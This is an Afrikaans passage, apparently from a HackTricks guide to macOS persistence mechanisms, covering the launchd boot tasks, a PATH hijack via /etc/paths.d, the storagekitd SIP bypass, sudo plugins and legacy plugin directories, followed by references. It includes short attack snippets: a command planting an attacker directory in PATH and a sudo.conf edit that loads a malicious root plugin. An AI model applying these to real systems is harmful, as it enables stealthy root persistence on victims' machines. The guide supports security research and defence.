Dit lyk asof die `plist` van `/System/Library/LaunchAgents/com.apple.amstoold.plist` hierdie binêre gebruik het terwyl dit ’n XPC-diens beskikbaar gestel het... die probleem is dat die binêre nie bestaan het nie, dus kon jy iets daar plaas en wanneer die XPC-diens aangeroep word, sou jou binêre aangeroep word.<sup>[[35]](#references)</sup>

Ek kan dit nie meer in my macOS vind nie.

### ~~xsanctl~~

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>Ligging

- **`/Library/Preferences/Xsan/.xsanrc`**
  - Worteltoegang vereis
  - **Sneller**: Wanneer die diens uitgevoer word (selde)

#### <span class="translation-source-anchor" id="description--exploit-7"></span>Beskrywing en uitbuiting

Dit is blykbaar nie baie algemeen om hierdie skrip uit te voer nie, en ek kon dit nie eens in my macOS vind nie. As jy dus meer inligting wil hê, kyk na die beskrywing.<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **Dit werk nie in moderne macOS-weergawes nie**

Dit is ook moontlik om hier **opdragte te plaas wat tydens opstart uitgevoer sal word.** Voorbeeld van ’n gewone rc.common-skrip:

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### <span class="translation-source-anchor" id="launchd-boot-tasks"></span>launchd-opstarttake

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- Nuttig om die sandbox te omseil: [🔴](https://emojipedia.org/large-red-circle) (worteltoegang nodig)
- Worteltoegang word vereis, plus óf ’n **SIP-omseiling** óf die **`kTCCServiceSystemPolicySysAdminFiles`**/toestemming vir volle skyftoegang, afhangend van die pad

#### <span class="translation-source-anchor" id="location-41"></span>Ligging

`launchd` sluit ’n plist in sy **`__TEXT,__config`** -afdeling in wat vroeë "opstarttake" beskryf. Verskeie verwysings na skripte/binêre lêers wat by verstek **nie** bestaan nie en deur ’n aanvaller geskep kan word:

- SIP-omseilversameling: **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- TCC/FDA-versameling: **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` bestaan reeds slegs op Sequoia en nuwer)

#### <span class="translation-source-anchor" id="description--exploitation-27"></span>Beskrywing en uitbuiting

Stort die ingebedde taaktafel uit om te sien watter lêers `launchd` sal uitvoer en watter sleutels ondersteun word (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…):

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

Deur een van die verwysde lêers te skep (bv. `/etc/rc.server`), laat `launchd` dit tydens die volgende (gebruikersruimte-)herlaai uitvoer. Die nuttigste inskrywings word deur SIP beperk of vereis TCC SysAdminFiles/Full Disk Access; dus is dit ’n tegniek op wortelvlak wat deur ’n herlaai geaktiveer word.<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

Die `rc.trampoline`-selflaaitaak voer tydens selflaai ’n **platform- (Apple-ondertekende) binêre lêer** uit wat in die NVRAM-veranderlike `apple-trusted-trampoline` gestoor is, maar **slegs wanneer die selflaai-argument `rc.trampoline=1` gestel is en SIP gedeaktiveer is** (met ’n groottelimiet van ongeveer 390&nbsp;KB en ’n beperking wat blokkering vereis of vinnige terugkeer afdwing). Omdat dit **worteltoegang + gedeaktiveerde SIP + ’n Apple-ondertekende loonvrag** vereis, is dit in die praktyk onbruikbaar vir volharding in die werklike wêreld en word dit hier slegs ter volledigheid gelys.<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/paths en /etc/paths.d (PATH-kaping)

- Nuttig om die sandbox te omseil: [🔴](https://emojipedia.org/large-red-circle) (worteltoegang nodig om te skryf)
- Worteltoegang vereis

#### <span class="translation-source-anchor" id="location-42"></span>Ligging

- **`/etc/paths`** en **`/etc/paths.d/*`** — word deur **`path_helper`** gelees (aangeroep vanuit `/etc/zprofile`) om die verstek-`PATH` by aanmelding saam te stel.

#### <span class="translation-source-anchor" id="description--exploitation-28"></span>Beskrywing en uitbuiting

Albei is in wortelbesit. Deur ’n aanvaller-beheerde gids vooraan te plaas (deur `/etc/paths` te wysig of ’n lêer in `/etc/paths.d/` te plaas), verskyn dié gids vroeg in die `PATH` van elke nuwe aanmeldingsdop, sodat ’n kwaadwillige binêre lêer met die naam van ’n algemene opdrag (`ls`, `git`, …) die werklike een **oorskadu** en loop wanneer die slagoffer dit die volgende keer aanroep.

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>storagekitd-SIP-omseiling (CVE-2024-44243)

Beskrywing: [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- Nuttig om die sandbox te omseil: [🔴](https://emojipedia.org/large-red-circle) (worteltoegang nodig)
- Worteltoegang vereis; die resultaat **omseil SIP**. Geaffekteerde macOS-weergawes: **15.0–15.1**; reggestel in **15.2**

#### <span class="translation-source-anchor" id="location-43"></span>Ligging

- Plaas ’n lêerstelselbondel in **`/Library/Filesystems/`**.

#### <span class="translation-source-anchor" id="description--exploitation-29"></span>Beskrywing en uitbuiting

`storagekitd` het die regte **`com.apple.rootless.install.heritable`** en het die binaries van lêerstelselbondels met daardie SIP-omseilingsvermoë **geërf**. Deur ’n kwaadwillige lêerstelselbondel te plant, kon ’n aanvaller kode uitvoer met ’n SIP-omseiling om **volgehoue kernuitbreidings** te installeer of in SIP-beskermde `LaunchDaemon`-gidse te skryf — volharding wat normale beskerming oorleef en verydel.<sup>[[46]](#references)</sup> Apple het dit in macOS Sequoia 15.2 reggestel.

### <span class="translation-source-anchor" id="sudo-plugins-etcsudoconf"></span>sudo-inproppe (/etc/sudo.conf)

Uiteensetting: [Oor die skryf van Sudo-inproppe (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- Nuttig om sandbox te omseil: [🔴](https://emojipedia.org/large-red-circle) (root is nodig om `/etc/sudo.conf` te skryf)
- Root word benodig om te installeer; daarna loop die inprop binne **elke `sudo`-aanroeping** (setuid-root-konteks)

#### <span class="translation-source-anchor" id="location-44"></span>Ligging

- **`/etc/sudo.conf`** — `Plugin`-reëls laai gedeelde objeklêers vanaf **`/usr/libexec/sudo/`** (of ’n absolute pad). Dit is by verstek afwesig (sudo gebruik ’n ingeboude beleid), dus is die skep daarvan ’n eenvoudige haakplek.

#### <span class="translation-source-anchor" id="description--exploitation-30"></span>Beskrywing en uitbuiting

`sudo` laai sy beleid-, goedkeurings- en ouditinproppe vanaf `/etc/sudo.conf`. Omdat `sudo` setuid-root is, voer ’n kwaadwillige gedeelde-objekinprop uit met **root-regte elke keer wanneer enige gebruiker `sudo` uitvoer** — volgehoue root-toegang wat ook elke sudo-opdrag kan sien.<sup>[[51]](#references)</sup> macOS kom met sudo 1.9.x, wat die inprop-API ondersteun.

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### <span class="translation-source-anchor" id="coremediaio-dal-plug-ins"></span>CoreMediaIO DAL-inproppe

Uiteensetting: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
Minimale voorbeeld: [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **Verouderde meganisme:** Afgekeur sedert macOS 12.3. macOS 14.1 en later deaktiveer verouderde video-inproppe by verstek. ’n Gebruiker moet verouderde video-ondersteuning vanuit Herstel terugstel voordat hierdie pad kan werk; ’n skryfbare gids alleen is nie genoeg nie. [Apple se huidige ondersteuningsriglyne](https://support.apple.com/en-us/108387).
- Root word benodig om in die inpropgids te skryf. Enige kode-uitvoering hang af van ’n versoenbare kliënt wat steeds DAL-inproppe laai; dit is nie tydens looptyd op macOS 26 getoets nie.

#### <span class="translation-source-anchor" id="location-45"></span>Ligging

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - Root word benodig
  - **Sneller:** ’n Versoenbare kamerakliënt lys toestelle op **nadat verouderde ondersteuning herstel is**. Kliëntbiblioteekvalidering kan ’n derdeparty-inprop blokkeer.

#### <span class="translation-source-anchor" id="description--exploitation-31"></span>Beskrywing en uitbuiting

CoreMediaIO-**DAL** -inproppe (Device Abstraction Layer) is deur sommige kamera-toepassings binne die proses gelaai. Apple se [kamera-uitbreidingsaanbieding](https://developer.apple.com/videos/play/wwdc2022/10022/) sê spesifiek dat verouderde DAL-inproppe **nie** met FaceTime, QuickTime Player of Photo Booth gewerk het nie, en dat baie ander kliënte biblioteekvalidering afdwing. Moderne [Core Media I/O-uitbreidings](https://developer.apple.com/documentation/coremediaio) loop buite die proses, met ’n aparte installasie- en goedkeuringsmodel. Die historiese tegniek binne die proses impliseer nie ’n algemene omseiling van Kamera-TCC op huidige macOS nie.<sup>[[53]](#references)[[54]](#references)</sup>

Leesalleen-waarneming op macOS 26: `/Library/CoreMediaIO/Plug-Ins/DAL` bestaan en is root-besit. Nóg verouderde ondersteuning nóg laaiing in enige kliënt is geverifieer.

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Directory Service-inproppe

Beskrywing: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **Verouderde, voorwaardelike meganisme:** Vereis root om te installeer en ’n inprop wat werklik opgestel en gelaai word. DirectoryService se inprop-API is afgekeur; raadpleeg die teiken-Mac se Open Directory-opstelling voordat jy dit as ’n selflaai-sneller beskou.

#### <span class="translation-source-anchor" id="location-46"></span>Ligging

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - Root vereis
  - **Sneller:** `dspluginhelperd` laai ’n geskikte, opgestelde inprop wanneer Open Directory dit nodig het. [Apple se gids vir die inprop-looptydomgewing](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) sê dat inproppe wat nie vir selflaai opgestel is nie, moontlik op aanvraag gelaai word wanneer hul node oopgemaak word.

#### <span class="translation-source-anchor" id="description--exploitation-32"></span>Beskrywing en uitbuiting

`dspluginhelperd` ondersteun verouderde DirectoryService-inpropbundels. ’n Kwaadwillige inprop kan ’n bevoorregte uitvoeringsroete wees waar die verouderde inprop aanvaar en geaktiveer word; dit is anders as PAM- en Magtigingsinproppe. Die teenwoordigheid van die gids bewys nie dat ’n nuutgeskrewe inprop met die volgende selflaai sal loop nie. Apple se plaaslike `dspluginhelperd(8)`- en `opendirectoryd(8)`-handleidings op macOS 26.5 lys steeds die helper en hierdie verouderde roete.<sup>[[53]](#references)</sup>

Leesalleen-waarneming op macOS 26: `/Library/DirectoryServices/PlugIns` en `/usr/libexec/dspluginhelperd` bestaan. Geen inprop is tydens hierdie toets geïnstalleer, opgestel of gelaai nie.

## <span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>Volhardingstegnieke en -nutsgoed

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [2025, die jaar van die inligtingsdief](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [Verder as die goeie ou LaunchAgents - 1 - dopopstartlêers](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [Verder as die goeie ou LaunchAgents - 18 - X11 en XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [Verder as die goeie ou LaunchAgents - 21 - Heropende toepassings](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [Verder as die goeie ou LaunchAgents - 20 - Terminal-voorkeure](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [Verder as die goeie ou LaunchAgents - 13 - Oudio-inproppe](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Oudio-eenheid-inproppe (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [Verder as die goeie ou LaunchAgents - 12 - QuickLook-inproppe](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [Verder as die goeie ou LaunchAgents - 22 - LoginHook en LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [Verder as die goeie ou LaunchAgents - 4 - cron-take](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [Verder as die goeie ou LaunchAgents - 2 - iTerm2-opstart](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [Verder as die goeie ou LaunchAgents - 7 - xbar-inproppe](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [Verder as die goeie ou LaunchAgents - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [Verder as die goeie ou LaunchAgents - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [Verder as die goeie ou LaunchAgents - 3 - aanmelditems](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [Verder as die goeie ou LaunchAgents - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [Verder as die goeie ou LaunchAgents - 24 - voueraksies](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [Voueraksies vir volharding op macOS (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [Verder as die goeie ou LaunchAgents - 27 - Dock-kortpaaie](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [Verder as die goeie ou LaunchAgents - 17 - kleurkiesers](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [Verder as die goeie ou LaunchAgents - 26 - Finder Sync-inproppe](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [Ontleding van volharding deur "Mac File Opener" (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [Verder as die goeie ou LaunchAgents - 16 - skermbeveiliging](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [Behou jou toegang: skermbeveiligers vir volharding op macOS (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [Verder as die goeie ou LaunchAgents - 11 - Spotlight-invoerders](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [Verder as die goeie ou LaunchAgents - 9 - voorkeurepaneel](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [Verder as die goeie ou LaunchAgents - 19 - periodieke skripte](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [Verder as die goeie ou LaunchAgents - 5 - inpropbare verifikasiemodules (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [Verder as die goeie ou LaunchAgents - 28 - magtigingsinproppe](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [Aanhoudende diefstal van aanmeldbewyse met magtigingsinproppe (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [Verby die goeie ou LaunchAgents - 30 - Die man-konfigurasielêer - man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [Verby die goeie ou LaunchAgents - 25 - Apache2-modules](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [Verby die goeie ou LaunchAgents - 31 - BSM-ouditraamwerk](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [Verby die goeie ou LaunchAgents - 23 - emond, die Event Monitor-daemon](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [Verby die goeie ou LaunchAgents - 29 - amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [Verby die goeie ou LaunchAgents - 15 - xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [Verby die goeie ou LaunchAgents - 10 - Toepassingskriplêers](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [Verby die goeie ou LaunchAgents - 32 - Dock-teël-inproppe](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [Verby die goeie ou LaunchAgents - 33 - Legstukke](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [Verby die goeie ou LaunchAgents - 34 - launchd-selflaaitake](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [Verby die goeie ou LaunchAgents - 35 - Behou volharding deur die NVRAM (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [Gebruik e-pos vir volharding op OS X (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Verdagte wysiging van Apple Mail-reëlplist (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [Kwaadwillige profiele - Een van die ernstigste bedreigings vir Macs (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [Die kuns van Mac-wanware Vol.1 - Hfst.0x2 Volharding (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [Ontleding van CVE-2024-44243, ’n macOS-SIP-omseiling deur kernuitbreidings (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [RCE en API-tokeneksfiltrasie deur Claude Code-projeklêers (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [Nuwe kwesbaarheid in GitHub Copilot en Cursor - Agterdeur in reëllêer (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome - Alternatiewe installasiemetodes (Eksterne uitbreidings)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [Verwyder ExtensionInstallForcelist in Chrome op Mac (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [Oor die skryf van Sudo-inproppe (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [Afstandbenutting van Mac via pasgemaakte URL-skemas (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [Twee macOS-volhardingstruuks wat inproppe misbruik (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [Minimale CoreMediaIO DAL-voorbeeld (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight: Ontleding van ’n Spotlight-gebaseerde macOS-TCC-kwesbaarheid (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Python se `site`-module-dokumentasie (.pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [Van Spotlight tot Apple Intelligence — Misbruik van ’n 0-dag om die data te steel wat macOS se KI aandryf](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — Pakketopstartkonfigurasielêers](https://peps.python.org/pep-0829/)
- [59] [Python 3.15 se `site`-dokumentasie — toegangspunte tydens opstart](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829 en `.start`-lêers](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
